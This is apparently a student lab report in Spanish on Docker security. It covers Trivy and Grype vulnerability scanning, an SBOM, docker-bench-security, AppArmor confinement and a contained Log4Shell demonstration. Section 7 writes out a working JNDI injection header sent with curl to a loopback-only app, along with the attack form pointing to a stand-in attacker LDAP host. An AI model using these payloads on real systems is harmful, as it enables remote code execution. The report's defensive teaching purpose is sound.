# RA2.2 · Seguridad en Docker

**Alumno:** Ruben Campos
**Módulo:** Puesta en producción segura — Ciclo de Especialización en Ciberseguridad (IES El Caminàs)
**Unidad:** RA2.2 — Nivel de seguridad requerido
**Entorno:** VM Kali Linux · Docker Engine 28.5.2 · Trivy · Syft · Grype

---

## Índice

1. [Introducción](#1-introducción)
2. [Preparación del entorno](#2-preparación-del-entorno)
3. [4.1.1 · Lectura y comprensión](#3-411--lectura-y-comprensión)
4. [4.2.1 · Práctica 1: escaneo de Log4Shell](#4-421--práctica-1-escaneo-de-log4shell)
5. [4.2.2 · Práctica 2: escaneo de WordPress](#5-422--práctica-2-escaneo-de-wordpress)
6. [4.2.3 · Práctica 3: SBOM con Syft y Grype](#6-423--práctica-3-sbom-con-syft-y-grype)
7. [4.3.1 · Exploit contenido de Log4Shell](#7-431--exploit-contenido-de-log4shell)
8. [4.4.1 · docker-bench-security](#8-441--docker-bench-security)
9. [4.5.1 · AppArmor](#9-451--apparmor)
10. [Conclusión](#10-conclusión)
11. [Bibliografía](#11-bibliografía)

---

## 1. Introducción

Docker empaqueta una aplicación con todo lo que necesita (código, librerías y configuración) en una imagen que se ejecuta de forma aislada sobre el mismo kernel del anfitrión. Ese aislamiento se apoya en dos tecnologías del kernel de Linux: los **namespaces**, que dan a cada contenedor su propia vista de procesos, red y ficheros, y los **cgroups**, que limitan los recursos (CPU, memoria, disco) que puede consumir.

Bien configurado, Docker mejora la seguridad frente a ejecutar las aplicaciones directamente en el host, pero una mala configuración abre nuevos agujeros. En esta práctica se trabaja esa superficie desde varios frentes, usando como hilo conductor **Log4Shell (CVE-2021-44228)**: escaneo de vulnerabilidades de imágenes (Trivy), demostración contenida de la vulnerabilidad, inventario de la cadena de suministro con un SBOM (Syft + Grype), auditoría del host (docker-bench-security) y confinamiento de un contenedor con AppArmor.

Se eligió **Kali Linux** porque las prácticas requieren Docker nativo sobre Linux y, en concreto, AppArmor, que es el control de acceso obligatorio propio de las distribuciones basadas en Debian.

---

## 2. Preparación del entorno

Se comprobó que Docker estaba instalado y funcionando. El usuario `kali` tiene `sudo` pero no pertenece al grupo `docker`, por lo que los comandos de Docker se ejecutan con `sudo`. Trivy y Syft ya estaban instalados; Grype se instaló con el instalador oficial en `/usr/local/bin`.

```bash
docker --version          # Docker version 28.5.2
command -v trivy syft git # /usr/bin/trivy, /usr/bin/syft, /usr/bin/git
```

![Entorno](capturas/01-entorno.png)

*Figura 1. Entorno Kali: Docker requiere `sudo` (el usuario no está en el grupo `docker`); Trivy y Syft instalados, Grype aún no.*

---

## 3. 4.1.1 · Lectura y comprensión

**Container security fundamentals, parte 1 — Los contenedores son procesos (Datadog).** Para el sistema operativo, un contenedor no es una máquina virtual sino un proceso normal del host. Al arrancar un contenedor de NGINX, el comando `ps` lo muestra como un proceso más de la máquina. Como son procesos, se inspeccionan con herramientas de Linux a través de `/proc`: con privilegios en el host, `/proc/[PID]/root` da acceso al sistema de ficheros del contenedor y `/proc/[PID]/environ` a sus variables de entorno, donde a menudo hay secretos. La lección de seguridad es que quien controla el host ve y controla los contenedores aunque no tenga Docker.

**Parte 2 — Aislamiento y namespaces (Datadog).** El aislamiento se basa en los *namespaces* del kernel, que dan a cada proceso una vista separada de los recursos. Linux tiene ocho (Mount, PID, Network, Cgroup, IPC, Time, UTS y User); Docker usa por defecto mnt, uts, ipc, pid y net. El *user namespace* permite ser root dentro del contenedor sin serlo en el host, lo que reduce el riesgo de fuga. Los namespaces son la base del aislamiento, pero por sí solos no aíslan del todo del host: la siguiente capa son las *capabilities*.

**Security (Docker Documentation).** Señala cuatro áreas: la seguridad del kernel (namespaces y cgroups), la superficie de ataque del demonio (corre como root, así que dar acceso al socket equivale a dar root del host), las lagunas en la configuración del contenedor y las defensas reforzadas del kernel. Docker arranca los contenedores quitando todas las *capabilities* menos las necesarias (lista blanca) y se complementa con Seccomp, AppArmor y SELinux. La idea de fondo es el mínimo privilegio.

---

## 4. 4.2.1 · Práctica 1: escaneo de Log4Shell

Se clona la aplicación vulnerable, se construye su imagen y se escanea con **Trivy** antes de arrancarla.

```bash
git clone https://github.com/christophetd/log4shell-vulnerable-app
cd log4shell-vulnerable-app
sudo docker build -t log4shell-app .
sudo trivy image log4shell-app | tee trivy-log4shell.txt
```

![Build](capturas/02-build-log4shell.png)

*Figura 2. Construcción de la imagen `log4shell-app` (base antigua `openjdk:8u181-jdk-alpine`).*

![Trivy Log4Shell](capturas/03-trivy-log4shell.png)

*Figura 3. Trivy detecta **CVE-2021-44228 (Log4Shell)**, CRÍTICA, en `log4j-core 2.14.1`. Totales: 310 vulnerabilidades en el SO base y 124 en el JAR de Java.*

| Paquete | Versión | CVE | Severidad | Corregido en |
|---|---|---|---|---|
| `log4j-core` | 2.14.1 | CVE-2021-44228 | CRITICAL | 2.15.0 / 2.12.2 / 2.3.1 |

Además aparecen CVE-2021-45046, CVE-2021-45105 y CVE-2021-44832 (log4j), y cientos de fallos heredados del SO antiguo. Trivy detecta todo esto **sin arrancar el contenedor**, solo analizando las capas de la imagen. La versión definitivamente segura de Log4j es la **2.17.0**.

---

## 5. 4.2.2 · Práctica 2: escaneo de WordPress

Se escanea a propósito una etiqueta **antigua** de WordPress, porque acumula muchas más vulnerabilidades y el informe es más ilustrativo.

```bash
sudo trivy image wordpress:5.0 | tee trivy-wordpress.txt
```

![Trivy WordPress](capturas/04-trivy-wordpress.png)

*Figura 4. `wordpress:5.0` (base Debian 9.7): **1158 vulnerabilidades** (81 críticas, 456 altas, 429 medias, 182 bajas).*

Partir de imágenes base viejas hereda cientos de fallos conocidos; conviene usar imágenes oficiales y actualizadas y volver a escanear tras cada cambio. (Versiones aún más antiguas, como la 4.0, usan un formato de imagen que el Docker actual ya no admite.)

---

## 6. 4.2.3 · Práctica 3: SBOM con Syft y Grype

Un **SBOM** (Software Bill of Materials) es el inventario de todo lo que lleva dentro una imagen. Se genera con **Syft** y se analiza con **dos herramientas distintas** (Trivy y Grype) para compararlas.

```bash
sudo syft log4shell-app -o cyclonedx-json=sbom.json       # 103 componentes
sudo trivy sbom sbom.json                                 # 204 vulns (CVE)
grype sbom:sbom.json | tee grype-sbom.txt                 # 593 vulns (GHSA)
```

![SBOM Syft](capturas/05-sbom-syft.png)

*Figura 5. SBOM generado con Syft (`sbom.json`, CycloneDX, 103 componentes).*

![Trivy sobre SBOM](capturas/06-trivy-sbom.png)

*Figura 6. Trivy sobre el SBOM: 80 (SO) + 124 (Java) = 204 vulnerabilidades; detecta CVE-2021-44228.*

![Grype sobre SBOM](capturas/07-grype-sbom.png)

*Figura 7. Grype sobre el SBOM: 593 vulnerabilidades (50 críticas, 169 altas); detecta Log4Shell como GHSA-jfh8-c2jp-5v3q, marcada `kev` (explotada conocida).*

**Comparación.** Con el mismo inventario los resultados son muy distintos (593 vs 204): la base de datos y la lógica de cada herramienta influyen mucho. Trivy identifica por **CVE** y cubre también secretos y malas configuraciones en otros modos; Grype identifica por **GHSA** y añade **EPSS** (probabilidad de explotación) y la marca **KEV**, lo que ayuda a priorizar. Conclusión: conviene usar más de una herramienta. La utilidad del SBOM es que, una vez generado, permite comprobar al instante si un CVE nuevo te afecta sin reescanear la imagen entera.

---

## 7. 4.3.1 · Exploit contenido de Log4Shell

Se demuestra la vulnerabilidad de forma **contenida**: la app se publica solo en loopback (`127.0.0.1:8082`) para que no sea accesible desde la red, y la cadena JNDI apunta a `127.0.0.1`, donde no hay servidor LDAP, así que no descarga ni ejecuta nada.

```bash
sudo docker run --name vuln -d -p 127.0.0.1:8082:8080 log4shell-app
curl 127.0.0.1:8082 -H 'X-Api-Version: ${jndi:ldap://127.0.0.1/comprobacion}'
sudo docker logs vuln | tail
```

![Exploit JNDI](capturas/08-exploit-jndi.png)

*Figura 8. En los logs aparece `Received a request for API version ${jndi:ldap://127.0.0.1/comprobacion}` y una traza de `com.sun.jndi.ldap.Connection`: Log4j ha interpretado la cadena e intentado la conexión LDAP (que falla). Prueba contenida de que el fallo es real.*

En un ataque real la cadena apuntaría al servidor LDAP del atacante (`${jndi:ldap://atacante/Exploit}`); Log4j descargaría una clase Java y la ejecutaría dentro del proceso, logrando **ejecución remota de código (RCE)**. La mitigación rápida es `-Dlog4j2.formatMsgNoLookups=true`; la corrección definitiva es actualizar Log4j a la **2.17.0**.

---

## 8. 4.4.1 · docker-bench-security

docker-bench-security comprueba decenas de buenas prácticas del **CIS Docker Benchmark**. Se ejecuta con el contenedor `vuln` en marcha.

```bash
git clone https://github.com/docker/docker-bench-security.git
cd docker-bench-security
sudo sh docker-bench-security.sh | tee docker-bench.txt
```

![docker-bench](capturas/09-docker-bench.png)

*Figura 9. Final del informe: 117 comprobaciones, puntuación 10, y los `[WARN]` del contenedor `vuln` (sin límite de memoria/CPU, FS raíz escribible, sin healthcheck).*

**Análisis de tres `[WARN]` de secciones distintas:**

- **1.1.1 — Separate partition for containers (host).** Comprueba que `/var/lib/docker` esté en una partición separada. Si no lo está, un contenedor que escriba sin control puede llenar el disco y tumbar el host (DoS). Se resuelve montando `/var/lib/docker` en su propia partición con cuota.
- **2.9 — Enable user namespace support (demonio).** Comprueba el remapeo de user namespaces. Por defecto, el root del contenedor es el root del host; si un atacante escapa siendo root, sería root en la máquina física. Se resuelve con `"userns-remap": "default"` en `/etc/docker/daemon.json` y reiniciando Docker.
- **4.1 — User for the container (imágenes).** El informe avisa «Running as root: vuln». Correr como root amplía el daño si la app se compromete (justo el caso de Log4Shell). Se resuelve con `USER appuser` en el Dockerfile o la opción `-u`.

---

## 9. 4.5.1 · AppArmor

AppArmor es un sistema de **control de acceso obligatorio (MAC)** del kernel: intercepta las llamadas al sistema de una aplicación y, si la acción no está en el perfil, la bloquea. En Kali está activo (`aa-status` muestra `docker-default` en enforce).

Se crea el perfil `pps-confinado`, que deja funcionar al contenedor pero le **prohíbe escribir** en `/etc`, `/root` y `/usr`:

```
#include <tunables/global>
profile pps-confinado flags=(attach_disconnected,mediate_deleted) {
  #include <abstractions/base>
  file,
  network,
  capability,
  deny /etc/** w,
  deny /root/** w,
  deny /usr/** w,
}
```

```bash
sudo apparmor_parser -r -W /etc/apparmor.d/pps-confinado
sudo aa-status | grep pps-confinado
# sin perfil: escribe en /etc
sudo docker run --rm ubuntu:24.04 bash -c "echo hola > /etc/prueba.txt && echo 'SIN perfil: escritura permitida en /etc'"
# con perfil: /tmp OK, /etc bloqueado
sudo docker run --rm --security-opt apparmor=pps-confinado ubuntu:24.04 \
  bash -c "echo hola > /tmp/ok.txt && echo '/tmp OK'; echo hola > /etc/prueba.txt && echo '/etc OK' || echo '/etc BLOQUEADO por AppArmor'"
```

![AppArmor](capturas/10-apparmor.png)

*Figura 10. Sin perfil el contenedor escribe en `/etc`; con `pps-confinado`, `/tmp` sigue funcionando pero `/etc` queda bloqueado por AppArmor («Permission denied»).*

Si el contenedor se viera comprometido, el atacante no podría modificar ficheros críticos de `/etc`, `/root` ni `/usr`.

---

## 10. Conclusión

Las prácticas recorren la seguridad de Docker de punta a punta sobre un caso real, Log4Shell. El escaneo con Trivy demuestra que una imagen puede llegar a producción con vulnerabilidades críticas embebidas en sus dependencias, detectables **antes** de desplegarla. La explotación contenida enseña por qué el CVE-2021-44228 fue tan grave y cómo contenerlo (aislamiento de red) y mitigarlo (actualizar la librería). docker-bench-security audita la configuración frente al CIS Benchmark, AppArmor aplica el mínimo privilegio confinando lo que un contenedor puede tocar, y el SBOM aporta la trazabilidad para reaccionar rápido ante futuras vulnerabilidades. Poner una aplicación en producción de forma segura exige vigilar el código propio, las dependencias, la configuración del entorno y los privilegios de ejecución.

---

## 11. Bibliografía

- Datadog Security Labs. *Container security fundamentals (parte 1 y 2)*. https://securitylabs.datadoghq.com/articles/container-security-fundamentals-part-1/ · https://securitylabs.datadoghq.com/articles/container-security-fundamentals-part-2/
- Docker. *Security*. https://docs.docker.com/engine/security/
- Christophetd. *log4shell-vulnerable-app*. https://github.com/christophetd/log4shell-vulnerable-app
- INCIBE-CERT. *Log4Shell: analysis of vulnerabilities in Log4j*. https://www.incibe.es/en/incibe-cert/blog/log4shell-analysis-vulnerabilities-log4j
- Shah, H. (2021). *Inside the code: How the Log4Shell exploit works*. Sophos News. https://news.sophos.com/en-us/2021/12/17/inside-the-code-how-the-log4shell-exploit-works/
- Docker. *docker-bench-security*. https://github.com/docker/docker-bench-security
- Docker. *AppArmor security profiles for Docker*. https://docs.docker.com/engine/security/apparmor/
- Anchore. *Syft* y *Grype*. https://github.com/anchore/syft · https://github.com/anchore/grype
- Aqua Security. *Trivy*. https://github.com/aquasecurity/trivy
